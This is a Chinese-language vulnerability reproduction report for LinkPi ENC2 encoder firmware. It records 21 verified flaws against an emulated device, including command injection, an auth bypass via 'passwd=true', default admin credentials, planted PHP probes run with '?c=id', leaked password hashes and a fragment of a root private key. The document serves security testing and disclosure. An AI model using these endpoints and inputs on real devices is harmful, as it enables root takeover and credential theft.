# LinkPi ENC2 20260930 漏洞复现交付

- 固件：`rootfs-enc2-20260930.zip` sha256 `cf6a085a4e20d24c71d0e7503679e89387117c6ca2ec0040d9f825809aae9f59`
  （75,116,686 B）；解包 `rootfs.img` sha256 `b4e64cde528e01891c0be4c4f639727f4610abb23de42ae279295dc585e8e146`
  （UBIFS，ubi_reader 展开 image_seq 1072423910）。
- 镜像：`linkpi-enc2:20260930`，digest
  `sha256:7a46fd63a3ae2a8774f7387ef156aa8310e6b8ccec33344009f08ef67eb855be`
  （vendor rootfs + qemu-arm-static；`docker run -itdP` 只发布 80/tcp；`/login.php` 200）。
- 范围：把 ENC1 20260930 的 20 条 `VULN-*` 在 ENC2 上逐条迁移核验，**20/20 PASS**；
  按要求不复现 `CVE-2026-155911` / `CVE-2026-155912`。
- 补丁（本轮）：在 ENC9 上挖掘到的 `VULN-relay-renamestorage-oldname-traversal` 同源 `root.php` 在 ENC2 同样成立，已实测回填 PASS（读回 `/root/.ssh/id_rsa`，与 ENC9 同一路径实证），见该报告与下表。
- 平台差异（影响迁移方式）：ENC2 无 `/link/bin/Monitor`（`/RPC6` 无后端），
  `VULN-jsonrpc-null-deref-dos` 改走 `/RPC2` → NetManager（`net.no_such_fn` 基线，未知 object 崩溃）；
  `/link/webflex`、`/usr/nginx/conf`、`/link/shell`（除 `init/chip.sh`）与 ENC1 相同；
  `/etc/passwd` root 组为 `0(root)`（ENC1 为 `0(audio)`，故 `id` 输出多 `1001(audio)` 组）。
- 新挖掘（ENC2 平台差异面）：未发现可独立成条的新 ≥7.0 漏洞（后续在 ENC9 上挖出 `VULN-relay-renamestorage-oldname-traversal`，同源 `root.php` 在 ENC2 同样成立，已作为第 21 条回填 PASS）。已核对并记录为候选（未形成 PASS 证据）：
  `/root/.ssh/authorized_keys` 在 ENC2 固件中新出现（含一把固件内无私钥的 RSA 公钥，`sshd_config`
  为 `PermitRootLogin yes`、`AuthorizedKeysFile .ssh/authorized_keys`，`service.json` 默认 `ssh:true`、
  `telnet:true`）；每台设备的 `/usr/local/etc/ssh_host_*` 主机密钥相同；
  `/etc/openvpn/client1.key`/`client2.key`/`ta.key` 为共用 VPN 客户端凭据（远端 120.78.2.184:1194）；
  `link/config/rpc.json`、`link/bin/dl_sdi_fw`（仅 `fac=sdi` 时由 `app.sh` 调用）；
  `ko/.load3531d.swp`、`link/shell/.mountUsb.sh.swp` 为固件残留的 vim 交换文件。
  另：`/root/.ssh/id_rsa` 与 `authorized_keys` 不配对（`ssh-keygen -y` 核对），
  root DES 口令哈希（`/etc/passwd`，与 ENC1 相同）用常见候选未破解。
- 每条三件套：`poc/VULN-*.py` + `evidence/VULN-*.pcap`（含本次 nonce）+
  `REPORT-VULN-*.md`（含「关键步骤 HTTP 报文」原始报文块），清单见 `MANIFEST.json`。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| VULN-appsh-onvif-gw-cmd-injection | PASS | 310 | evidence/VULN-appsh-onvif-gw-cmd-injection.pcap | poc/VULN-appsh-onvif-gw-cmd-injection.py | REPORT-VULN-appsh-onvif-gw-cmd-injection.md | GET /config/onv_e3148929.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-appsh-rtty-config-cmd-injection | PASS | 206 | evidence/VULN-appsh-rtty-config-cmd-injection.pcap | poc/VULN-appsh-rtty-config-cmd-injection.py | REPORT-VULN-appsh-rtty-config-cmd-injection.md | GET /config/rtty_d4c53d3c.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-default-admin-creds | PASS | 108 | evidence/VULN-default-admin-creds.pcap | poc/VULN-default-admin-creds.py | REPORT-VULN-default-admin-creds.md | admin/admin session -> /dashboard.php 200, /sys.php 200 |
| VULN-flvlive-null-deref-dos | PASS | 84 | evidence/VULN-flvlive-null-deref-dos.pcap | poc/VULN-flvlive-null-deref-dos.py | REPORT-VULN-flvlive-null-deref-dos.md | nginx-http-flv-module flv_live NULL-deref worker crash via GET /flv?port=1935&app=live HTTP/1.0 without Host; no-Host /flv trigger -> 0 bytes (eof=True); held keeper connection dropped (eof); dashboard 302 after trigger (worker respawned); repeat trigger identical (2nd keeper dropped) |
| VULN-flvlive-stream-leak-dos | PASS | 6024 | evidence/VULN-flvlive-stream-leak-dos.pcap | poc/VULN-flvlive-stream-leak-dos.py | REPORT-VULN-flvlive-stream-leak-dos.md | nginx-http-flv-module 1.2.4 /flv leaks one ngx_rtmp_live_stream_t per unique stream name (facb13cd fix absent): unique 200 -> <stream> 1->201; unique 200 -> <stream> 201->401; worker RSS 15356->15516 kB (+160 kB for 400 unique names) |
| VULN-gpiosh-eval-hardware-cmd-injection | PASS | 122 | evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap | poc/VULN-gpiosh-eval-hardware-cmd-injection.py | REPORT-VULN-gpiosh-eval-hardware-cmd-injection.md | GET /config/gpio_e5bd89ab.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-jsonrpc-null-deref-dos | PASS | 66 | evidence/VULN-jsonrpc-null-deref-dos.pcap | poc/VULN-jsonrpc-null-deref-dos.py | REPORT-VULN-jsonrpc-null-deref-dos.md | baseline /RPC2 net.no_such_fn -> HTTP 200; POST /RPC2 rpcz_6dd8cac4.no_such_method -> HTTP 502; recheck /RPC2 net.no_such_fn -> HTTP 502; /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| VULN-lph-login-typejuggling-auth-bypass | PASS | 120 | evidence/VULN-lph-login-typejuggling-auth-bypass.pcap | poc/VULN-lph-login-typejuggling-auth-bypass.py | REPORT-VULN-lph-login-typejuggling-auth-bypass.md | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n    "data": {\n        "enable": false,\n        "server": "ntp1.aliyun.com",\n  '; GET /config/LPHAUTH_RV_eaa64e53be14c25390e627f1_f4c99417.txt -> 'LPHAUTH_RV_eaa64e53be14c25390e627f1_f4c99417 uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-monitor-api-auth-bypass-rce | PASS | 90 | evidence/VULN-monitor-api-auth-bypass-rce.pcap | poc/VULN-monitor-api-auth-bypass-rce.py | REPORT-VULN-monitor-api-auth-bypass-rce.md | GET /config/rce.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-netmanager-rpc-cmd-injection | PASS | 440 | evidence/VULN-netmanager-rpc-cmd-injection.pcap | poc/VULN-netmanager-rpc-cmd-injection.py | REPORT-VULN-netmanager-rpc-cmd-injection.md | GET /config/nm_1d3a0488.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-nginx-config-alias-disclosure | PASS | 166 | evidence/VULN-nginx-config-alias-disclosure.pcap | poc/VULN-nginx-config-alias-disclosure.py | REPORT-VULN-nginx-config-alias-disclosure.md | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 52618 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| VULN-relay-ctx-cmdinj-multi | PASS | 86 | evidence/VULN-relay-ctx-cmdinj-multi.pcap | poc/VULN-relay-ctx-cmdinj-multi.py | REPORT-VULN-relay-ctx-cmdinj-multi.md | GET /config/net_07f02654.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-relay-rtmpconf-execpull-rce | PASS | 110 | evidence/VULN-relay-rtmpconf-execpull-rce.pcap | poc/VULN-relay-rtmpconf-execpull-rce.py | REPORT-VULN-relay-rtmpconf-execpull-rce.md | GET /config/rtmp_1133e8d4.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-relay-saveconfigfile-filewrite-rce | PASS | 88 | evidence/VULN-relay-saveconfigfile-filewrite-rce.pcap | poc/VULN-relay-saveconfigfile-filewrite-rce.py | REPORT-VULN-relay-saveconfigfile-filewrite-rce.md | GET /fwprobe_b720a113.php?c=id -> 'FWPROBE_RV-b746c5208c029450b30dcc29_b720a113\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_b720a113.txt -> 'FWPROBE_RV-b746c5208c029450b30dcc29_b720' |
| VULN-relay-systemcrontab-cmd-injection | PASS | 86 | evidence/VULN-relay-systemcrontab-cmd-injection.pcap | poc/VULN-relay-systemcrontab-cmd-injection.py | REPORT-VULN-relay-systemcrontab-cmd-injection.md | GET /config/cron_606acd1f.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-relay-updaterecordfilesname-traversal-rce | PASS | 102 | evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap | poc/VULN-relay-updaterecordfilesname-traversal-rce.py | REPORT-VULN-relay-updaterecordfilesname-traversal-rce.md | GET /upr_44307315/x.php?c=id -> 'UPREN_RV_12da119168f0a14004620632_44307315\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'; client 192.168.65.1 |
| VULN-update-unsigned-tar-runonce-rce | PASS | 152 | evidence/VULN-update-unsigned-tar-runonce-rce.pcap | poc/VULN-update-unsigned-tar-runonce-rce.py | REPORT-VULN-update-unsigned-tar-runonce-rce.md | GET /config/upd_d8b3a67e.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)\nnonce=RV-'; container-side source 192.168.65.1 |
| VULN-uploadconf-tzselect-rce | PASS | 76 | evidence/VULN-uploadconf-tzselect-rce.pcap | poc/VULN-uploadconf-tzselect-rce.py | REPORT-VULN-uploadconf-tzselect-rce.md | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| VULN-uploadpatch-tar-symlink-rce | PASS | 50 | evidence/VULN-uploadpatch-tar-symlink-rce.pcap | poc/VULN-uploadpatch-tar-symlink-rce.py | REPORT-VULN-uploadpatch-tar-symlink-rce.md | GET /up_1a514457.php?c=id -> 'UPPATCH_RV-ceac814772ef93b6f51aa10a_1a514457\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1 |
| VULN-uploadres-traversal-rce | PASS | 50 | evidence/VULN-uploadres-traversal-rce.pcap | poc/VULN-uploadres-traversal-rce.py | REPORT-VULN-uploadres-traversal-rce.md | GET /lp_uploadres_probe.php -> 'VULNPROBE uid=0(root) gid=0(root) groups=0(root),1001(audio)\n REMOTE=192.168.65.1'; REMOTE_ADDR=192.168.65.1 |
| VULN-relay-renamestorage-oldname-traversal | PASS | 102 | evidence/VULN-relay-renamestorage-oldname-traversal.pcap | poc/VULN-relay-renamestorage-oldname-traversal.py | REPORT-VULN-relay-renamestorage-oldname-traversal.md | GET /files/rn_902dfb88.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA3+zAQM59PJyh'; -----BEGIN RSA PRIVATE KEY----- |

总计 21 条：PASS=21 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
